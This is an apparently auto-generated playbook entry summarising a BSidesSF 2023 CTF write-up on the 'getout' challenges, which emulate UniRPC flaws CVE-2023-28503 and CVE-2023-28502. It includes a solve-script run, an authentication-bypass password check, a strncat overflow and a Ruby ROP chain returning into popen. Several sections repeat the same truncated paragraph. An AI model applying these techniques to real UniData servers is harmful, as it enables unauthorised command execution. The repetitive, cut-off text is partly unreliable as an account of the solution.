# getout1 warmup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D9FAE0511A2D45C0`
> Repository: BSidesSF/ctf-2023-release
> Original path: getout1-warmup/solution/writeup.md
> Source: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/getout1-warmup/solution/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `obfuscation`
**Platform:** CTF 2023 Release
**Difficulty:** 

## Description

Getout is a series of three different challenges, based on a research project I did over the winter on Rocket Software's UniData application. UniData (and other software they make) comes with a server called UniRPC, which functions very similarly to getoutrpc. My intention for the three parts of getout are: Solving getout1-warmup requires understanding how the RPC protocol works, which, as I said, is very similar to UniRPC In getout2-gettoken, I emulated CVE-2023-28503 as best I could In getout3-apply, I emulated CVE-2023-28502 but made it much, much harder to exploit Let's take a look at each!

## Concept

Getout is a series of three different challenges, based on a research project I did over the winter on Rocket Software's UniData application. UniData (and other software they make) comes with a server called UniRPC, which functions very similarly to getoutrpc. My intention for the three parts of getout are: Solving getout1-warmup requires understanding how the RPC protocol works, which, as I said, is very similar to UniRPC In getout2-gettoken, I emulated CVE-2023-28503 as best I could In getout3-apply, I emulated CVE-2023-28502 but made it much, much harder to exploit Let's take a look at each!

## Objective

Reproduce the documented solution for getout1 warmup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- getout1-warmup
- getout1-warmup` (command 2)
- getout1-warmup` (command 3)
- getout2-gettoken

## Tools

strings, openssl

## Phases

### analysis: `getout1-warmup`

The warmup is largely about reverse engineering enough of the protocol to implement it. You can find libgetout.rb in my solution, but the summary is that: You connect to the RPC service You send messages to the server, which are basically just a header, then a body comprised of a series of packed fields (integers, strings, etc) The first message starts with an integer opcode: Opcode 0 = "list services" Opcode 1 = "execute a service" Once a service is executed, a different binary takes over, whic

```c
int main(int argc, char *argv[])
{
  int s = atoi(argv[1]);

  packet_body_t *response = packet_body_create_empty();
  packet_body_add_int(response, 0);
  packet_body_add_file(response, FLAG_FILE, 1);
  packet_body_add_file(response, NARRATIVE_FILE, 0);
  packet_body_send(s, 2, response);
  packet_body_destroy(response);

  return 0;
}
```

### analysis: `getout1-warmup` (command 2)

The warmup is largely about reverse engineering enough of the protocol to implement it. You can find libgetout.rb in my solution, but the summary is that: You connect to the RPC service You send messages to the server, which are basically just a header, then a body comprised of a series of packed fields (integers, strings, etc) The first message starts with an integer opcode: Opcode 0 = "list services" Opcode 1 = "execute a service" Once a service is executed, a different binary takes over, whic

```ruby
begin
  s = connect(*get_host_port())
  flag, narrative = use(s, 'ping')

  puts "Fetched narrative: #{ narrative }"
  check_flag(flag, terminate: true)
  exit 0
ensure
  s.close if s
end
```

### analysis: `getout1-warmup` (command 3)

The warmup is largely about reverse engineering enough of the protocol to implement it. You can find libgetout.rb in my solution, but the summary is that: You connect to the RPC service You send messages to the server, which are basically just a header, then a body comprised of a series of packed fields (integers, strings, etc) The first message starts with an integer opcode: Opcode 0 = "list services" Opcode 1 = "execute a service" Once a service is executed, a different binary takes over, whic

Documented artifact:
$ ruby ./solve.rb 
Loading checker...
--------
Challenge name:        getout1-warmup
Expected flag:         <REDACTED_FLAG> ("4354467b796f75722d636c69656e742d7365656d732d746f2d62652d776f726b696e677d")
Using TCP host/port:   getout1-warmup-e6a12797.challenges.bsidessf.net:1337
--------
Connected to RPC service! RPC services available:
* ping
* gettoken
* apply

Fetched narrative: Welcome to The Program, human! Your copy of Get Out Solutions seems to be working. Standby for further instructions!
Fetched flag: <REDACTED_FLAG> ("4354467b796f75722d636c69656e742d7365656d732d746f2d62652d776f726b696e677d")
Looks good!

### analysis: `getout2-gettoken`

As I already mentioned, this is designed to emulate CVE-2023-28503, which is an authentication bypass vulnerability in Rocket Software's UniData software. In the original vulnerability, the username :local: had a predictable password; specifically, the password for :local: was always ::, where username is a username on the system, uid is the associated user id, and gid is a non-zero value. I implemented a very similar function for getout2-gettoken, which looks like: So basically, the username is

```c
if(!strcmp(username, ":testuser:")) {
    // Test user

    char *uid = strchr(password, ':');
    if(!uid) {
      return 0;
    }

    *uid = '\0';
    uid++;

    char *gid = strchr(uid, ':');
    if(!gid) {
      return 0;
    }
    *gid = '\0';
    gid++;

    struct passwd *userinfo = getpwnam(password);
    if(!userinfo) {
      return 0;
    }

    if(userinfo->pw_uid != atoi(uid)) {
      return 0;
    }

    if(!atoi(gid)) {
      return 0;
    }

    return 1;
```

### analysis: `getout3-apply`

The final part of this challenge was designed to be similar to CVE-2023-28502, but I decided to make it a bit harder. The core issue is using strncat multiple times with the same buffer size, to concatenate multiple arguments: The problem is that strncat terminates on a NUL byte, and we want to return to an address to call popen! Luckily, immediately after calling the strncat functions, the message is encrypted: The key/IV for the encryption algorithm are hardcoded into the binary, which means w

```c
strncat(buffer + strlen(buffer), body->args[1].value.s.value, REGISTER_BUFFER_SIZE);
  strncat(buffer + strlen(buffer), body->args[2].value.s.value, REGISTER_BUFFER_SIZE);
  strncat(buffer + strlen(buffer), body->args[3].value.s.value, REGISTER_BUFFER_SIZE);
  strncat(buffer + strlen(buffer), body->args[4].value.s.value, REGISTER_BUFFER_SIZE);
  strncat(buffer + strlen(buffer), body->args[5].value.s.value, REGISTER_BUFFER_SIZE);
  strncat(buffer + strlen(buffer), uuid, REGISTER_BUFFER_SIZE);
```

**Expected:** output of the encrypted block.

### analysis: `getout3-apply` (command 2)

The final part of this challenge was designed to be similar to CVE-2023-28502, but I decided to make it a bit harder. The core issue is using strncat multiple times with the same buffer size, to concatenate multiple arguments: The problem is that strncat terminates on a NUL byte, and we want to return to an address to call popen! Luckily, immediately after calling the strncat functions, the message is encrypted: The key/IV for the encryption algorithm are hardcoded into the binary, which means w

```c
size_t length = encrypt((uint8_t*)buffer, strlen(buffer) + 1);
  send_simple_binary_response(s, 0, (uint8_t*)buffer, length);
```

**Expected:** output of the encrypted block.

### analysis: `getout3-apply` (command 3)

The final part of this challenge was designed to be similar to CVE-2023-28502, but I decided to make it a bit harder. The core issue is using strncat multiple times with the same buffer size, to concatenate multiple arguments: The problem is that strncat terminates on a NUL byte, and we want to return to an address to call popen! Luckily, immediately after calling the strncat functions, the message is encrypted: The key/IV for the encryption algorithm are hardcoded into the binary, which means w

```ruby
puts "* Generating a ROP Chain..."
  ROP = [
    POP_EDI_RET,
    CMD_ADDRESS,
    POP_ESI_POP_R15_RET,
    R_ADDRESS,
    rand(0..0xffffffffffffffff),
    POPEN_ADDRESS,
    rand(0..0xffffffffffffffff),
  ].pack('QQQQQQQ')
  puts " => #{ ROP.unpack('H*') }"
  puts
```

**Expected:** output of the encrypted block.

## Source

- Repository: `BSidesSF/ctf-2023-release`
- Path: `getout1-warmup/solution/writeup.md`
- Commit: `d70810417443c014be4496ece97787db2d75e7ee`
- URL: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/getout1-warmup/solution/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
